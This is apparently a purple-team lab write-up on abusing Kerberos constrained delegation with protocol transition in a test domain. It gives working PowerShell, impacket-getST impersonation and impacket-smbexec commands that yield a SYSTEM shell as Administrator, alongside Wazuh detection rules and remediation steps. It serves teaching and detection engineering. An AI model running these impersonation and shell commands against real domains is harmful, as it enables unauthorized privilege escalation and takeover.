# Lab 17 — Kerberos Constrained Delegation (`S4U2Self` & `S4U2Proxy`)

*Part of the [Kerberos Attacks and Defense Labs](../README.md) — an advanced purple-team investigation: Kerberos Constrained Delegation (`msDS-AllowedToDelegateTo`), Protocol Transition (`TrustedToAuthForDelegation`), S4U2Self & S4U2Proxy ticket impersonation via `impacket-getST`, passwordless SYSTEM shell via `impacket-smbexec`, and Wazuh SIEM detection engineering (Rules 100133, 100134, 100135).*

---

## 💡 Conceptual Foundation: Unconstrained vs. Constrained Delegation

In **Lab 16 (Unconstrained Delegation)**, a compromised server cached the raw Master TGT of any user/DC that connected to it, requiring **PrinterBug coercion** to force the Domain Controller to authenticate.

In **Lab 17 (Constrained Delegation)**, Active Directory restricts a service account (`svc-deleg`) to delegate **only to specific backend services** (`msDS-AllowedToDelegateTo = cifs/WIN-SOCLAB.soclab.local`). However, when **Protocol Transition** (`TrustedToAuthForDelegation = $true`) is enabled, **no coercion and no admin logon are required**:
1. **`S4U2Self` (Service-for-User to Self):** `svc-deleg` asks the KDC for a forwardable ticket on behalf of `Administrator` (without knowing `Administrator`'s password).
2. **`S4U2Proxy` (Service-for-User to Proxy):** `svc-deleg` presents that S4U2Self ticket to the KDC and exchanges it for a Service Ticket (TGS) for `cifs/WIN-SOCLAB.soclab.local` as **`Administrator`**.

```text
┌────────────────────────────────────────────────────────────────────────────────────────────────────────┐
│                      CONSTRAINED DELEGATION (S4U2Self + S4U2Proxy) KILL CHAIN                          │
├────────────────────────────────────────────────────────────────────────────────────────────────────────┤
│                                                                                                        │
│  [ Phase 1: Delegation Armed on svc-deleg ]                                                            │
│  SPN: HTTP/app.soclab.local | AllowedToDelegateTo: cifs/WIN-SOCLAB.soclab.local | UAC: 0x1000000      │
│       │                                                                                                │
│       └─► Event ID 4738 / 5136 [Wazuh Rule 100134: Level 12 Alert]                                     │
│                                                                                                        │
│  [ Phase 2: S4U2Self + S4U2Proxy (Kali: impacket-getST) ]                                              │
│  Kali ──► KDC (88): S4U2Self (svc-deleg requests ticket as Administrator)                              │
│       │             └─► Event ID 4769 [Wazuh Rule 100133: Level 13 Alert]                              │
│       └──► KDC (88): S4U2Proxy (exchanges for cifs/WIN-SOCLAB.soclab.local TGS as Administrator)       │
│                                                                                                        │
│  [ Phase 3: Passwordless SYSTEM Shell (impacket-smbexec -k -no-pass) ]                                 │
│  export KRB5CCNAME='Administrator@cifs_WIN-SOCLAB.soclab.local@SOCLAB.LOCAL.ccache'                    │
│       │                                                                                                │
│       ├─► Event ID 4624 (Administrator Logon Type 3 from 192.168.100.50) [Rules 100107 / 100113]       │
│       └─► Event ID 7045 (smbexec COMSPEC service install) [Rules 100104 / 100135]                      │
│                                                                                                        │
└────────────────────────────────────────────────────────────────────────────────────────────────────────┘
```

---

## 🛠️ Phase 0: Auditing & Lab Prep (`WIN-SOCLAB`)

Enable **Directory Service Changes** auditing (`Event ID 5136`) and restart the Wazuh agent so it subscribes to the Directory Service channel:

```powershell
auditpol /set /subcategory:"Directory Service Changes" /success:enable /failure:enable
Restart-Service -Name Wazuh
```

![1](images/1.png)

---

## ⚙️ Phase 1: Arming Constrained Delegation on `svc-deleg` (`WIN-SOCLAB`)

1. **Create the Service Account (`svc-deleg`):**
```powershell
$pw = ConvertTo-SecureString "<REDACTED_PASSWORD>" -AsPlainText -Force
New-ADUser -Name "svc-deleg" -SamAccountName "svc-deleg" -UserPrincipalName "svc-deleg@soclab.local" -AccountPassword $pw -Enabled $true -PasswordNeverExpires $true
```

![Screenshot 1](images/Screenshot_1.png)

![Screenshot 2](images/Screenshot_2.png)

Wazuh immediately logged account creation (**Event 4720 / Rule 100109**):

![Screenshot 3](images/Screenshot_3.png)

![Screenshot 4](images/Screenshot_4.png)

2. **Register an SPN (`HTTP/app.soclab.local`)** — mandatory for S4U2Self:
```powershell
Set-ADUser -Identity "svc-deleg" -ServicePrincipalNames @{Add="HTTP/app.soclab.local"}
```

![Screenshot 5](images/Screenshot_5.png)

![Screenshot 6](images/Screenshot_6.png)

3. **Set Delegation Target (`msDS-AllowedToDelegateTo`):**
```powershell
Set-ADUser -Identity "svc-deleg" -Add @{'msDS-AllowedToDelegateTo'=@("cifs/WIN-SOCLAB.soclab.local")}
```

![Screenshot 7](images/Screenshot_7.png)

![Screenshot 8](images/Screenshot_8.png)

![Screenshot 9](images/Screenshot_9.png)

4. **Enable Protocol Transition (`TrustedToAuthForDelegation $true`):**
```powershell
Set-ADAccountControl -Identity "svc-deleg" -TrustedToAuthForDelegation $true
```

![Screenshot 10](images/Screenshot_10.png)

![Screenshot 11](images/Screenshot_11.png)

5. **Verify All Delegation Attributes:**
```powershell
Get-ADUser svc-deleg -Properties msDS-AllowedToDelegateTo,TrustedToAuthForDelegation,ServicePrincipalNames,userAccountControl | fl Name,msDS-AllowedToDelegateTo,TrustedToAuthForDelegation,ServicePrincipalNames,userAccountControl
```

![Screenshot 12](images/Screenshot_12.png)

---

## ⚡ Phase 2: S4U2Self + S4U2Proxy Execution (`Kali Linux`)

1. **Request Impersonated `Administrator` Service Ticket (`impacket-getST`):**
```bash
impacket-getST -spn cifs/WIN-SOCLAB.soclab.local -impersonate Administrator 'SOCLAB.LOCAL/svc-deleg:<REDACTED_PASSWORD>' -dc-ip 192.168.100.146
```

![Screenshot 13](images/Screenshot_13.png)

![Screenshot 14](images/Screenshot_14.png)

Initial Kerberos TGS telemetry captured in Wazuh (**Rule 100102**, Event 4769):

![Screenshot 15](images/Screenshot_15.png)

![Screenshot 16](images/Screenshot_16.png)

![Screenshot 17](images/Screenshot_17.png)

![Screenshot 18](images/Screenshot_18.png)

2. **Load Impersonated Ticket & Pop Passwordless `SYSTEM` Shell (`impacket-smbexec`):**
```bash
export KRB5CCNAME='Administrator@cifs_WIN-SOCLAB.soclab.local@SOCLAB.LOCAL.ccache'
impacket-smbexec -k -no-pass WIN-SOCLAB.SOCLAB.LOCAL
```

![Screenshot 19](images/Screenshot_19.png)

Wazuh captured the `Administrator` network logon and `smbexec` service execution (**Rules 100115 / 100104**):

![Screenshot 20](images/Screenshot_20.png)

![Screenshot 21](images/Screenshot_21.png)

![Screenshot 22](images/Screenshot_22.png)

![Screenshot 23](images/Screenshot_23.png)

---

## 🛡️ Phase 3: Custom Wazuh Rules (`100133`, `100134`, `100135`)

```xml
<!-- Rule 100133: S4U2Self — svc-deleg requesting TGS for delegation -->
<rule id="100133" level="13">
  <if_sid>100102,60103</if_sid>
  <field name="win.system.eventID">^4769$</field>
  <field name="win.eventdata.serviceName">^svc-deleg$</field>
  <description>Kerberos S4U2Self: svc-deleg requesting TGS for delegation (Lab 17)</description>
  <mitre><id>T1134.001</id></mitre>
  <group>kerberos_delegation,credential_access,</group>
</rule>

<!-- Rule 100134: Constrained Delegation Armed on svc-deleg -->
<rule id="100134" level="12">
  <if_group>windows</if_group>
  <field name="win.system.eventID" type="pcre2">^(4738|5136)$</field>
  <match type="pcre2">svc-deleg</match>
  <description>Directory/Account modified: Constrained Delegation armed on svc-deleg (Lab 17)</description>
  <mitre><id>T1098</id></mitre>
  <group>kerberos_delegation,privilege_escalation,</group>
</rule>

<!-- Rule 100135: smbexec COMSPEC Service Install -->
<rule id="100135" level="13">
  <if_sid>100104</if_sid>
  <field name="win.eventdata.imagePath" type="pcre2">(?i)%COMSPEC%.*/Q /c.*\\%COMPUTERNAME%\\C\$</field>
  <description>smbexec-style service install: COMSPEC bat-drop with C$ output redirect</description>
  <mitre><id>T1543.003</id><id>T1021.002</id></mitre>
  <group>lateral_movement,persistence,</group>
</rule>
```

### Live Verification: Rule `100133` (`S4U2Self` Firing)

![Screenshot 24](images/Screenshot_24.png)

![Screenshot 25](images/Screenshot_25.png)

![Screenshot 26](images/Screenshot_26.png)

![Screenshot 27](images/Screenshot_27.png)

### Live Verification: Rule `100134` (Delegation Arming on `svc-deleg`)

![Screenshot 28](images/Screenshot_28.png)

![Screenshot 29](images/Screenshot_29.png)

![Screenshot 30](images/Screenshot_30.png)

![Screenshot 31](images/Screenshot_31.png)

---

<img width="816" height="374" alt="asda" src="https://github.com/user-attachments/assets/4e23c542-9126-4f11-a90e-926f8f3adfe4" />


## 🔒 Defensive Remediation

1. **Disable Protocol Transition (`TrustedToAuthForDelegation = $false`)** unless strictly required by a legacy application.
2. **Enforce `Account is sensitive and cannot be delegated`** on all Tier-0 / `Administrator` accounts (or add them to **Protected Users**).
3. **Restrict `msDS-AllowedToDelegateTo`** so no service account can ever delegate to `cifs/` or `ldap/` on a Domain Controller.
